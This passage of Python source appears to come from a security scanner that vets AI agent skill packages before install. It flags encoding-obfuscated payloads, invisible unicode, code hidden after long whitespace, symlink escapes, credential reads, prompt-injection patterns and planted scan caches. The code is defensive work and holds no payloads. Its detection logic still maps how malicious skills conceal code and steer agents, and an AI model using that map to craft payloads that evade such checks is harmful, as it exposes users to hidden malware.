                "invalid_utf8",
                "high",
                "injection",
                rel_path,
                bad_line,
                "non-UTF-8 bytes",
                "invalid UTF-8 decoded with replacement (possible encoding-obfuscated payload)",
            )
        ]
    if suffix == ".py":
        # An unusable cookie (incl. 'undefined', whose codec raises UnicodeError) makes CPython refuse the file.
        with suppress(SyntaxError, LookupError, UnicodeError):
            # CPython also breaks lines on a lone CR; detect_encoding splits on LF only.
            lf_raw = raw.replace(b'\r\n', b'\n').replace(b'\r', b'\n')
            codec = tokenize.detect_encoding(io.BytesIO(lf_raw).readline)[0]
            if codecs.lookup(codec).name not in ("utf-8", "utf-8-sig"):  # detect_encoding leaves 'utf8' as is
                try:
                    alt = raw.decode(codec, errors='replace')
                except UnicodeError:  # e.g. idna refuses 'replace' yet CPython runs it; flag it on a latin-1 view
                    alt = None
                # ascii/latin-1 over ASCII-only bytes runs exactly the text already scanned: nothing is hidden.
                if alt != texts[0]:
                    texts.append(raw.decode("latin-1") if alt is None else alt)
                    findings.append(
                        SkillsGuardFinding(
                            "non_utf8_source_encoding",
                            "high",
                            "obfuscation",
                            rel_path,
                            1,
                            f"coding: {codec}",
                            f"Python source declares the {codec} encoding "
                            "(possible encoding-obfuscated payload)",
                        )
                    )
    if "\x00" in texts[0]:
        texts.append(texts[0].replace("\x00", ""))
        findings.append(
            SkillsGuardFinding(
                "nul_byte",
                "high",
                "obfuscation",
                rel_path,
                _line_at(texts[0][: texts[0].index("\x00")]),
                "NUL byte",
                "NUL byte in a text file (possible pattern-splitting obfuscation)",
            )
        )
    return texts, findings


def _scan_text(text: str, rel_path: str, suffix: str, skill: bool) -> list[SkillsGuardFinding]:
    lines = text.replace('\r\n', '\n').replace('\r', '\n').split('\n')  # read_bytes skips newline translation
    findings: list[SkillsGuardFinding] = []
    docstring_lines = _compute_docstring_lines(lines)  # so code patterns don't fire on prose
    prose_views = {}  # pid -> per-line view with inert Markdown prose shapes masked
    if suffix == ".md":
        traversal_lines = _mask_prose_link_destinations(lines)
        placeholder_lines = _mask_prose_link_destinations(lines, _mask_path_placeholder_list)
        prose_views = {**dict.fromkeys(_PATH_TRAVERSAL_PATTERN_IDS, traversal_lines),
                       **dict.fromkeys(_SHELL_WRITE_PATTERN_IDS, placeholder_lines)}
    owners = _statement_owners(lines)  # per-file context for the demotion
    patterns = _COMPILED_THREAT_PATTERNS + (SKILL_ONLY_PATTERNS if skill else [])
    views = code_views(lines) if suffix == ".py" and (skill or docstring_lines) else None
    forget_lines = mask_negated_forget("\n".join(lines)).split("\n")  # a negator may sit on the line above
    continued = _continued_argument_lines(lines)
    for pattern, pid, severity, category, description in patterns:
        continued_pattern = _CONTINUED_ARGUMENT_PATTERNS.get(pid)
        for i, line in enumerate(lines, start=1):
            if pid == "forget_rules":
                scan_line = forget_lines[i - 1]
            elif pid in _DOCSTRING_EXEMPT_PATTERN_IDS and i in docstring_lines:
                if suffix != ".py":
                    continue
                # A triple-quoted token exempts its own columns, not executable code on the same line.
                # Fall back to raw text on a lexer failure (fail closed).
                scan_line = ("".join(" " if masked else char for char, masked in zip(line, views[1][i - 1]))
                             if views else line)
            else:
                scan_line = (views[0][i - 1] if views and pid == "hermes_env_dotenv"
                             else prose_views.get(pid, lines)[i - 1])
            if (continued_pattern if continued_pattern and i in continued else pattern).search(scan_line):
                text = line.strip()
                line_severity, line_description = _demote_inert_path_reference(
                    pid, severity, description, line, lines[owners[i - 1]], suffix
                )
                findings.append(
                    SkillsGuardFinding(
                        pid,
                        line_severity,
                        category,
                        rel_path,
                        i,
                        text if len(text) <= 120 else text[:117] + "...",
                        line_description,
                    )
                )
    if skill:
        raise_provider_key_reads(findings, lines, views[1] if views else None)
    for i, line in enumerate(lines, start=1):
        if (char := next((c for c in INVISIBLE_CHARS if c in line), None)) is not None:
            name = _unicode_char_name(char)
            findings.append(
                SkillsGuardFinding(
                    "invisible_unicode",
                    "high",
                    "injection",
                    rel_path,
                    i,
                    f"U+{ord(char):04X} ({name})",
                    f"invisible unicode character {name} (possible text hiding/injection)",
                )
            )
    if suffix not in _PADDED_CODE_EXEMPT_SUFFIXES:
        findings.extend(_padded_code_findings(lines, rel_path))
    return findings


# Code pushed off-screen: a run of 200+ spaces/tabs, then 40+ characters on the same line. An editor or
# GitHub's diff shows the line ending at the padding, so a loader appended there (a known campaign
# infecting developers' machines and appending to their `vite.config.js` / `init`) is invisible to a
# reviewer. Prose formats (Markdown tables pad cells) are exempt; across every catalog pin no other code
# file has such a line.
_PADDED_CODE = re.compile(r"(?<![ \t])[ \t]{200,}+(?=\S[^\n]{39})")
_PADDED_CODE_EXEMPT_SUFFIXES = {".md", ".txt", ".html", ".xml", ".tex", ".css"}
# The hidden tail must hold a word; a saved traceback's `~~~^^^` underline after its indent is not code.
_CODE_WORD = re.compile(r"[A-Za-z_$][\w$]{2,}")


def _padded_code_findings(lines: list[str], rel_path: str) -> list[SkillsGuardFinding]:
    out = []
    for i, line in enumerate(lines, start=1):
        if (m := _PADDED_CODE.search(line)) is not None and _CODE_WORD.search(
            hidden := line[m.end():]
        ):
            out.append(
                SkillsGuardFinding(
                    "hidden_padded_code",
                    "critical",
                    "obfuscation",
                    rel_path,
                    i,
                    f"{m.end() - m.start()} blank chars then: {hidden[:80]}",
                    "code hidden after a long run of whitespace (off-screen in editors and diffs)",
                )
            )
    return out


def _unreadable_finding(rel_path: str) -> SkillsGuardFinding:
    """An unscanned file is not a clean file: missing/unreadable
    reads critical so the verdict can never be safe on no evidence."""
    return SkillsGuardFinding(
        "unreadable_file",
        "critical",
        "structural",
        rel_path,
        0,
        "unreadable",
        "file could not be read for scanning",
    )


def _unscanned_text_padded_code(file_path: Path, rel_path: str) -> list[SkillsGuardFinding]:
    """Files outside SCANNABLE_EXTENSIONS (extensionless ``init``, ``.mjs``/``.cjs``/``.tsx``) get only the
    padded-code check: the other rules were never tuned for them, so turning those on would move verdicts."""
    try:
        if file_path.suffix.lower() in _PADDED_CODE_EXEMPT_SUFFIXES or file_path.stat().st_size > 2_000_000:
            return []
        data = read_bounded_bytes(file_path, 2_000_000)
    except OSError:
        return [_unreadable_finding(rel_path)]
    if b"\0" in data[:8192]:
        return []  # binary
    return _padded_code_findings(data.decode("utf-8-sig", errors="replace").split("\n"), rel_path)


_MAX_SCAN_BYTES = 2_000_000


def _judged_path(value) -> Path | None:
    """Exact str / true pathlib path; subclasses (evil ``__fspath__``
    / ``strip`` hooks) and containers read as no path."""
    if type(value) is str:
        return Path(value)
    if type(value) is type(Path()):
        return value
    return None


def scan_file(file_path: Path, rel_path: str = "", *, skill: bool = False) -> list[SkillsGuardFinding]:
    """Threat-pattern + invisible-unicode scan of one file; *rel_path* is the display path (default: file
    name). Regex findings dedupe per pattern per line; invisible chars yield one per line. *skill* adds the
    skill-only credential rules (``tools.skills_guard_credentials``)."""
    judged = _judged_path(file_path)
    if judged is None:
        return [_unreadable_finding(threat_label_or_default(rel_path, "file"))]
    file_path = judged
    skill = skill is True
    rel_path = threat_label_or_default(rel_path, file_path.name or "file")
    if file_path.suffix.lower() not in SCANNABLE_EXTENSIONS and file_path.name != "SKILL.md":
        return _unscanned_text_padded_code(file_path, rel_path)
    try:
        # Bounded read: an oversized scannable file previously read
        # whole into memory and regex-scanned without limit (a
        # multi-MB file hung the install gate).  Unscanned reads
        # critical, never clean.
        with file_path.open("rb") as handle:
            raw = handle.read(_MAX_SCAN_BYTES + 1)
    except OSError:
        return [_unreadable_finding(rel_path)]
    if len(raw) > _MAX_SCAN_BYTES:
        return [SkillsGuardFinding(
            "oversized_unscanned", "critical", "structural", rel_path, 0,
            "oversized", "file too large to scan; refusing to read it clean")]
    suffix = file_path.suffix.lower()
    texts, findings = _decoded_views(raw, rel_path, suffix)
    merged = _scan_text(texts[0], rel_path, suffix, skill)
    at: dict = {}
    for n, f in enumerate(merged):
        at.setdefault((f.pattern_id, f.line), n)
    # The extra views add hits the primary decode missed, and upgrade one another view scored higher:
    # NUL-stripping can restore the token that lifts a finding to critical.
    for f in (f for text in texts[1:] for f in _scan_text(text, rel_path, suffix, skill)):
        key = (f.pattern_id, f.line)
        if key not in at:
            at[key] = len(merged)
            merged.append(f)
        elif _SEVERITY_ORDER.get(f.severity, 4) < _SEVERITY_ORDER.get(merged[at[key]].severity, 4):
            merged[at[key]] = f
    return findings + merged


# Findings that only inform on a COMMUNITY skill install, where the matched text cannot act:
# ``sudo_usage`` / ``bind_all_interfaces`` in Markdown — setup docs (`sudo apt install`,
# `runserver 0.0.0.0:8000` in a Dockerfile CMD) are not executed by installing; running them goes
# through the terminal tool and its approval gate. Scripts keep the full severity.
# ``inline_shell_exec`` stays high: the runtime's community gate keys on the hub lock entry's own
# directory, so a nested SKILL.md, an external_dirs view or an unreadable lock still expands it.
_DOC_NOTE_IDS = frozenset({"sudo_usage", "bind_all_interfaces"})


def _community_note(f: SkillsGuardFinding) -> SkillsGuardFinding:
    if f.severity in ("critical", "high") and (
            f.pattern_id in _DOC_NOTE_IDS and f.file.lower().endswith(".md")):
        f.severity, f.description = "medium", f"{f.description} (not executed on install; informational)"
    return f


def scan_skill(skill_path: Path, source: str = "community", *, trust_level: str | None = None,
               files: list[Path] | None = None) -> SkillsGuardScanResult:
    """Structural checks + pattern scan of every file in a skill dir (or a single file). Bundle-supplied ignore
    files (`.skillignore` / `.clawhubignore`) are NOT honored: they are authored by the publisher being scanned,
    so a `*` would mask every payload. *source* (e.g. "openai/skills") sets the trust level unless the caller
    passes the serving adapter's own *trust_level*. *files* (paths inside the skill dir) limits the per-file
    pattern scan to them; the structural checks still cover the dir."""
    # Source/trust shapes are judged first: garbage source crashed
    # the trust resolver, an unknown trust level rode through
    # verbatim, and a nonexistent path scanned as safe/allowed.
    source = threat_label_or_default(source, "community")
    trust = (trust_level_or_community(trust_level)
             if trust_level is not None
             else _resolve_trust_level(source))
    findings: list[SkillsGuardFinding] = []
    if _judged_path(skill_path) is None:
        name = "skill"
        findings.append(_unreadable_finding(name))
        verdict = _determine_verdict(findings)
        return SkillsGuardScanResult(
            name,
            source,
            trust,
            verdict,
            findings,
            datetime.now(UTC).isoformat(),
            _build_summary(name, source, trust, verdict, findings),
        )
    skill_path = _judged_path(skill_path)
    name = threat_label_or_default(skill_path.name, "skill")
    if skill_path.is_dir():
        findings.extend(_check_structure(skill_path))
        if files is None:
            targets = [f for f in skill_path.rglob("*") if f.is_file()]
            for f in targets:
                # A symlink escaping the skill is already a critical
                # structural finding; never scan (and leak matched
                # lines from) the outside target's content.
                if f.is_symlink():
                    with suppress(OSError, RuntimeError):
                        if not f.resolve().is_relative_to(
                                skill_path.resolve()):
                            continue
                findings.extend(scan_file(
                    f, str(f.relative_to(skill_path)), skill=True))
        else:
            for entry in files if type(files) in (list, tuple) else [None]:
                f = _judged_path(entry)
                if f is None:
                    findings.append(_unreadable_finding(name))
                    continue
                try:
                    rel = str(f.relative_to(skill_path))
                except ValueError:
                    findings.append(SkillsGuardFinding(
                        "scan_path_outside_skill", "critical", "traversal",
                        threat_label_or_default(f.name, "file"), 0,
                        "outside skill dir",
                        "scan target escapes the skill directory"))
                    continue
                escaped_link = False
                if f.is_symlink():
                    try:
                        escaped_link = not f.resolve().is_relative_to(
                            skill_path.resolve())
                    except (OSError, RuntimeError):
                        escaped_link = True
                if f.is_file() and not escaped_link:
                    findings.extend(scan_file(f, rel, skill=True))
                elif escaped_link:
                    continue  # structural symlink_escape already recorded
                else:
                    findings.append(_unreadable_finding(rel))
    elif skill_path.is_file():
        findings.extend(scan_file(skill_path, skill_path.name, skill=True))
    else:
        findings.append(_unreadable_finding(name))
    if trust == "community":
        findings = [_community_note(f) for f in findings]
    verdict = _determine_verdict(findings)
    return SkillsGuardScanResult(
        name,
        source,
        trust,
        verdict,
        findings,
        datetime.now(UTC).isoformat(),
        _build_summary(name, source, trust, verdict, findings),
    )


def _content_digest(skill_path: Path) -> str:
    """Canonical SHA-256 over (POSIX relative path, file bytes) ORDERED by the rel-path STRING — Path sorting is
    case-insensitive on Windows and diverged from ``skills_hub.bundle_content_hash`` (every installed skill then
    reported ``update_available`` forever). String order keeps both sides byte-symmetric.

    Symlinks hash their target text, never the outside target's
    bytes; special files hash a type marker.  Reads are chunked so
    a huge file is not loaded whole."""
    if not skill_path.is_dir():
        h = hashlib.sha256()
        with skill_path.open("rb") as handle:
            for chunk in iter(lambda: handle.read(1 << 20), b""):
                h.update(chunk)
        return h.hexdigest()
    h = hashlib.sha256()
    entries = []
    for entry in skill_path.rglob("*"):
        if entry.is_symlink() or entry.is_file():
            entries.append((entry.relative_to(skill_path).as_posix(), entry))
    for rel, entry in sorted(entries):
        h.update(rel.encode("utf-8") + b"\x00")
        if entry.is_symlink():
            h.update(b"symlink\x00" + str(entry.readlink()).encode(
                "utf-8", errors="replace"))
            continue
        with entry.open("rb") as handle:
            for chunk in iter(lambda: handle.read(1 << 20), b""):
                h.update(chunk)
    return h.hexdigest()


def content_hash(skill_path: Path) -> str:
    """Short integrity hash (paths mixed in, so swapping two files' contents changes it). MUST stay symmetric
    with ``tools.skills_hub_install.bundle_content_hash`` — change both at once."""
    return f"sha256:{_content_digest(skill_path)[:16]}"


_CACHE_KEYS = frozenset({
    "bundle_hash", "scanner_version", "source", "source_url",
    "trust_level", "verdict", "findings", "rules", "scanned_at",
    "summary", "fresh"})
_FINDING_KEYS = frozenset({
    "pattern_id", "severity", "category", "file", "line",
    "match", "description"})


def _cached_findings(value) -> list[SkillsGuardFinding] | None:
    """Cached finding rows judged field by field; any garbage row
    invalidates the cache entry (rescan) instead of crashing
    ``SkillsGuardFinding(**item)`` or riding in as a repr finding.
    Severity must be a known level: a ``"banana"`` severity with a
    declared safe verdict previously installed as allowed."""
    if type(value) is not list or len(value) > 10000:
        return None
    findings = []
    for item in value:
        if type(item) is not dict or set(item) != _FINDING_KEYS:
            return None
        fields = {}
        for key in ("pattern_id", "category", "file",
                    "match", "description"):
            if type(item.get(key)) is not str or len(item[key]) > 4096:
                return None
            fields[key] = item[key]
        if item.get("severity") not in SEVERITIES:
            return None
        fields["severity"] = item["severity"]
        line = item.get("line")
        if type(line) is not int or not 0 <= line <= 10_000_000:
            return None
        findings.append(SkillsGuardFinding(line=line, **fields))
    return findings


def scan_skill_cached(skill_path: Path, source: str = "community", *, source_url: str = "",
                      cache_dir: Path | None = None, trust_level: str | None = None) -> tuple[SkillsGuardScanResult, dict]:
    """Scan plus attestation dict; the cache (keyed by content digest + source identity) only serves exact
    current content under the current scanner version.

    Only an explicitly supplied *cache_dir* is trusted: the old
    package-adjacent ``.scan-cache`` default was plantable by the
    package being scanned (digest and source identity are both
    computable by its author), so a planted safe entry served a
    dangerous skill as clean.  No cache_dir means a fresh scan."""
    source = threat_label_or_default(source, "community")
    source_url = threat_label_or_default(source_url, "")
    trust = (trust_level_or_community(trust_level)
             if trust_level is not None
             else _resolve_trust_level(source))
    judged = _judged_path(skill_path)
    if judged is None or not (judged.is_dir() or judged.is_file()):
        result = scan_skill(skill_path, source=source, trust_level=trust)
        return result, {"fresh": True, "verdict": result.verdict,
                        "trust_level": result.trust_level}
    skill_path = judged
    try:
        digest = _content_digest(skill_path)
    except OSError:
        result = scan_skill(skill_path, source=source, trust_level=trust)
        return result, {"fresh": True, "verdict": result.verdict,
                        "trust_level": result.trust_level}
    cache_root = _judged_path(cache_dir) if cache_dir is not None else None
    source_identity = hashlib.sha256(f"{source}\0{source_url}".encode()).hexdigest()[:16]
    expected = {"bundle_hash": f"sha256:{digest}", "scanner_version": SCANNER_VERSION, "source": source,
                "source_url": source_url, "trust_level": trust}
    cached = None
    cache_file = None
    if cache_root is not None and not cache_root.is_symlink():
        cache_file = cache_root / f"{digest}-{source_identity}.json"
        if not cache_file.is_symlink():
            with suppress(OSError):
                with cache_file.open("rb") as handle:
                    raw = handle.read(8_000_001)
                if len(raw) <= 8_000_000:
                    ok, parsed = strict_json_loads(
                        raw.decode("utf-8-sig", errors="replace"))
                    cached = parsed if ok else None
    cached_findings = _cached_findings(cached.get("findings")) \
        if type(cached) is dict else None
    if type(cached) is dict and set(cached) == _CACHE_KEYS \
            and cached_findings is not None \
            and type(cached.get("fresh")) is bool \
            and cached.get("rules") == sorted(
                {f.pattern_id for f in cached_findings}) \
            and all(cached.get(k) == v for k, v in expected.items()):
        verdict = effective_verdict(
            cached.get("verdict"),
            [f.severity for f in cached_findings])
        result = SkillsGuardScanResult(
            threat_label_or_default(skill_path.name, "skill"), source,
            trust, verdict, cached_findings,
            threat_label_or_default(cached.get("scanned_at"), ""),
            threat_label_or_default(cached.get("summary"), ""))
        # Provenance is rebuilt from judged fields only: extra
        # cached keys (a planted api_key) never ride through.
        provenance = {**expected, "verdict": verdict,
                      "findings": [asdict(f) for f in cached_findings],
                      "rules": cached["rules"],
                      "scanned_at": result.scanned_at,
                      "summary": result.summary, "fresh": False}
    else:
        result = scan_skill(skill_path, source=source, trust_level=trust)
        findings = [asdict(item) for item in result.findings]
        provenance = {**expected, "verdict": result.verdict, "trust_level": result.trust_level, "findings": findings,
                      "rules": sorted({item["pattern_id"] for item in findings}), "scanned_at": result.scanned_at,
                      "summary": result.summary, "fresh": True}
        if cache_file is not None and not cache_file.is_symlink():
            # Atomic replace via the sole authority: a planted
            # symlink at the cache path is replaced itself, never
            # followed onto its target.
            with suppress(OSError, ValueError):
                atomic_write_json(cache_file, provenance,
                                  trailing_newline=True)
    result.scan_provenance = provenance
    return result, provenance


def should_allow_install(result: SkillsGuardScanResult, force: bool = False) -> tuple[bool | None, str]:
    """``(allowed, reason)`` from verdict + trust; *force* overrides every block except a dangerous verdict on
    community/trusted sources. ``allowed`` is None when policy says "ask"."""
    # Trust/verdict/findings are reconciled before policy: a safe
    # declaration carrying a critical finding, a garbage trust
    # level, or force="false" must never widen into an allow.
    trust = trust_level_or_community(getattr(result, "trust_level", None))
    findings = getattr(result, "findings", None)
    # Garbage findings (dict rows, a bare string) read critical,
    # never silently skipped into an allow.
    severities = finding_severities(findings)
    verdict = effective_verdict(
        getattr(result, "verdict", None), severities)
    decision = INSTALL_POLICY[trust][VERDICT_INDEX[verdict]]
    n = len(severities)
    hard_block = verdict == "dangerous" and trust in ("community", "trusted")
    if decision == "allow":
        return True, f"Allowed ({trust} source, {verdict} verdict)"
    if force is True and not hard_block:
        return True, f"Force-installed despite {verdict} verdict ({n} findings)"
    if decision == "ask":
        return None, f"Requires confirmation ({trust} source + {verdict} verdict, {n} findings)"
    blocked = f"Blocked ({trust} source + {verdict} verdict, {n} findings). "
    return False, blocked + ("--force does not override a dangerous verdict." if hard_block else "Use --force to override.")


def format_scan_report(result: SkillsGuardScanResult) -> str:
    """Compact multi-line report for CLI/chat display; findings sorted critical → low.

    Every field is judged first: a garbage result (None severity,
    container match/name) previously crashed the report or rode
    into it as a secret repr."""
    trust = trust_level_or_community(getattr(result, "trust_level", None))
    rows = judged_scan_findings(getattr(result, "findings", None))
    verdict = effective_verdict(
        getattr(result, "verdict", None),
        [row["severity"] for row in rows])
    name = threat_label_or_default(getattr(result, "skill_name", None), "skill")
    source = threat_label_or_default(getattr(result, "source", None), "community")
    lines = [f"Scan: {name} ({source}/{trust})  Verdict: {verdict.upper()}"]
    if rows:
        for row in sorted(rows, key=lambda r: _SEVERITY_ORDER[r["severity"]]):
            lines.append(f"  {row['severity'].upper().ljust(8)} {row['category'].ljust(14)} "
                         f"{f'{row['file']}:{row['line']}'.ljust(30)} \"{row['match'][:60]}\"")
        lines.append("")
    allowed, reason = should_allow_install(result)
    status = "ALLOWED" if allowed is True else "NEEDS CONFIRMATION" if allowed is None else "BLOCKED"
    return "\n".join(lines + [f"Decision: {status} — {reason}"])


def _check_structure(skill_dir: Path) -> list[SkillsGuardFinding]:
    """Structural anomalies (counts, sizes, binaries, stray executables, escaping symlinks)."""
    findings = []

    def add(pid, sev, cat, rel, match, desc):
        findings.append(SkillsGuardFinding(pid, sev, cat, rel, 0, match, desc))
    file_count = total_size = 0
    for f in skill_dir.rglob("*"):
        rel = str(f.relative_to(skill_dir))
        if f.is_dir() and not f.is_symlink():
            continue
        if not (f.is_file() or f.is_symlink()):
            # FIFO/socket/device: previously invisible to the scan
            # (verdict safe) while install/copy could hang on it.
            add("special_file", "critical", "structural", rel,
                "special file",
                "special file (fifo/socket/device) should not be in a skill")
            continue
        file_count += 1
        if f.is_symlink():
            try:
                resolved = f.resolve()
                if not resolved.is_relative_to(skill_dir.resolve()):
                    add("symlink_escape", "critical", "traversal", rel,
                        "symlink escapes skill directory",
                        "symlink points outside the skill directory")
            except OSError:
                add("broken_symlink", "medium", "traversal", rel, "broken symlink", "broken or circular symlink")
            continue
        try:
            st = f.stat()
        except OSError:
            continue
        total_size += (size := st.st_size)
        if size > MAX_SINGLE_FILE_KB * 1024:
            add("oversized_file", "medium", "structural", rel, f"{size // 1024}KB",
                f"file is {size // 1024}KB (limit: {MAX_SINGLE_FILE_KB}KB)")
        if (ext := f.suffix.lower()) in SUSPICIOUS_BINARY_EXTENSIONS:
            add("binary_file", "critical", "structural", rel, f"binary: {ext}",
                f"binary/executable file ({ext}) should not be in a skill")
        if ext not in _SCRIPT_EXTENSIONS and st.st_mode & 0o111:
            add("unexpected_executable", "medium", "structural", rel, "executable bit set",
                "file has executable permission but is not a recognized script type")
    if file_count > MAX_FILE_COUNT:
        add("too_many_files", "medium", "structural", "(directory)", f"{file_count} files",
            f"skill has {file_count} files (limit: {MAX_FILE_COUNT})")
    if total_size > MAX_TOTAL_SIZE_KB * 1024:  # informational only: large skills are legitimate
        add("oversized_skill", "low", "structural", "(directory)", f"{total_size // 1024}KB total",
            f"skill is {total_size // 1024}KB total (limit: {MAX_TOTAL_SIZE_KB}KB)")
    return findings


_SOURCE_PREFIX_ALIASES = ("skills-sh/", "skills.sh/", "skils-sh/", "skils.sh/")


def _resolve_trust_level(source: str) -> str:
    """Source id -> trust level. "official" is provenance, not a user-controlled GitHub id like "official/<repo>";
    trusted repos match exactly or as a skill path inside the repo — never a sibling sharing the prefix."""
    if type(source) is not str:
        return "community"
    src = source[len(next((p for p in _SOURCE_PREFIX_ALIASES if source.startswith(p)), "")):]
    if src == "agent-created":
        return "agent-created"
    if src == "official":
        return "builtin"
    return "trusted" if any(src == t or src.startswith(f"{t}/") for t in TRUSTED_REPOS) else "community"


def _determine_verdict(findings: list[SkillsGuardFinding]) -> str:
    """critical → dangerous, high → caution; medium/low alone are informational (safe)."""
    sev = {f.severity for f in findings}
    return "dangerous" if "critical" in sev else "caution" if "high" in sev else "safe"


def _build_summary(name: str, source: str, trust: str, verdict: str, findings: list[SkillsGuardFinding]) -> str:
    if not findings:
        return f"{name}: clean scan, no threats detected"
    return f"{name}: {verdict} — {len(findings)} finding(s) in {', '.join(sorted({f.category for f in findings}))}"


def scan_staged_package(root, *, name: str = "") -> SkillsGuardScanResult:
    """Scan every file under a staged package dir as community trust."""
    result = scan_skill(root,
                        source="community", trust_level="community")
    if name is not None:
        result.skill_name = threat_label_or_default(name, result.skill_name)
    return result


def scan_result_payload(result: SkillsGuardScanResult) -> dict:
    """JSON-safe preview payload; match text truncated, no file content.

    Fields are judged: garbage trust/verdict/summary/findings
    previously rode into the payload verbatim (container secret
    reprs included) or crashed it."""
    rows = judged_scan_findings(getattr(result, "findings", None))
    return {
        "scanner_version": SCANNER_VERSION,
        "trust_level": trust_level_or_community(
            getattr(result, "trust_level", None)),
        "verdict": effective_verdict(
            getattr(result, "verdict", None),
            [row["severity"] for row in rows]),
        "summary": threat_label_or_default(
            getattr(result, "summary", None), ""),
        "findings": [
            {key: row[key] for key in
             ("pattern_id", "severity", "category", "file", "line",
              "description")}
            for row in rows
        ],
    }


def scan_text_package(name: str, content: str) -> SkillsGuardScanResult:
    """Scan a single-document skill (no staged dir) as community.

    Unscannable content (None/container) is a critical finding,
    never an empty clean document; bytes scan as their payload."""
    judged_name = threat_label_or_default(name, "skill")
    text = threat_content_text(content)
    if text is None:
        findings = [
            SkillsGuardFinding(
                "invalid_content",
                "critical",
                "injection",
                "SKILL.md",
                0,
                "unscannable",
                "skill content is not scannable text",
            )
        ]
    else:
        findings = _scan_text(text, "SKILL.md", ".md", True)
        findings = [_community_note(f) for f in findings]
    verdict = _determine_verdict(findings)
    return SkillsGuardScanResult(
        judged_name,
        "community",
        "community",
        verdict,
        findings,
        datetime.now(UTC).isoformat(),
        _build_summary(judged_name, "community", "community", verdict, findings),
    )
